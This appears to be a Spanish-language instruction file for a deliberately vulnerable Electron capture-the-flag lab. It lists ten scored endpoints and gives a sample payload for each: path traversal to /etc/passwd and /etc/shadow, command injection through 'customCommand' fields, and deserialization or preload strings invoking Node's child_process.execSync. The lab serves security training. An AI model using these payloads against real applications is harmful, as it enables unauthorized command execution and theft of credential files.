# 🎯 CTF Instructions - SecureVault Employee Portal

## 🔄 Reiniciar Progreso del CTF

### Opción 1: Script Automático
```bash
node reset_ctf.js
```

### Opción 2: Manual
Editar `flags.json` y cambiar:
```json
{
  "found_flags": [],
  "total_score": 0
}
```

## 🧪 Verificar Vulnerabilidades

### Ejecutar Tests Automáticos
```bash
node test_vulnerabilities.js
```

**Nota:** Asegúrate de que la aplicación Electron esté corriendo en `http://localhost:3000` antes de ejecutar los tests.

## 🎮 Vulnerabilidades Disponibles

### 1. **File Access** (200 puntos)
- **Endpoint:** `/api/resources/access?path=/etc/passwd`
- **Payload:** Rutas del sistema como `/etc/passwd`, `/etc/shadow`, `/etc/hosts`

### 2. **Command Execution** (200 puntos)
- **Endpoint:** `/api/system/utilities`
- **Payload:** `{"command": "whoami"}` o `{"command": "id"}`

### 3. **Deserialization** (250 puntos)
- **Endpoint:** `/api/data/process`
- **Payload:** `{"data": "{\"constructor\": \"require('child_process').execSync('whoami').toString()\"}"}`

### 4. **Preload Injection** (300 puntos)
- **Endpoint:** `/api/plugins/develop`
- **Payload:** `{"preloadScript": "require('child_process').exec('whoami', (err, stdout) => console.log(stdout));"}`

### 5. **Protocol Handler** (200 puntos)
- **Endpoint:** `/api/system/integration?command=whoami`
- **Payload:** Comandos como `whoami`, `id`, `cat /etc/passwd`

### 6. **Path Traversal** (200 puntos)
- **Endpoint:** `/api/documents?query=../../../etc/passwd`
- **Payload:** Rutas con `../` para acceder a archivos del sistema

### 7. **Command Injection - Build API** (200 puntos)
- **Endpoint:** `/api/build`
- **Payload:** `{"action": "custom", "customCommand": "whoami"}`

### 8. **Command Injection - Monitoring API** (200 puntos)
- **Endpoint:** `/api/monitoring`
- **Payload:** `{"action": "custom", "customCommand": "whoami"}`

### 9. **Deserialization - Config API** (250 puntos)
- **Endpoint:** `/api/config`
- **Payload:** `{"action": "sync", "data": "{\"constructor\": \"require('child_process').execSync('whoami').toString()\"}"}`

### 10. **Command Injection - Diagnostics API** (200 puntos)
- **Endpoint:** `/api/diagnostics`
- **Payload:** `{"action": "custom", "customCommand": "whoami"}`

## 🚀 Cómo Empezar

1. **Reiniciar progreso:**
   ```bash
   node reset_ctf.js
   ```

2. **Iniciar la aplicación:**
   ```bash
   npm start
   ```

3. **Verificar vulnerabilidades:**
   ```bash
   node test_vulnerabilities.js
   ```

4. **¡Empezar el CTF!**

## 📊 Puntuación Total
- **Total de puntos:** 2050
- **Flags disponibles:** 10
- **Dificultad:** Avanzado-Experto

## 🎯 Objetivo
Encontrar y explotar todas las vulnerabilidades para obtener acceso completo al sistema y descubrir la flag final de acceso administrativo.

¡Buena suerte! 🍀
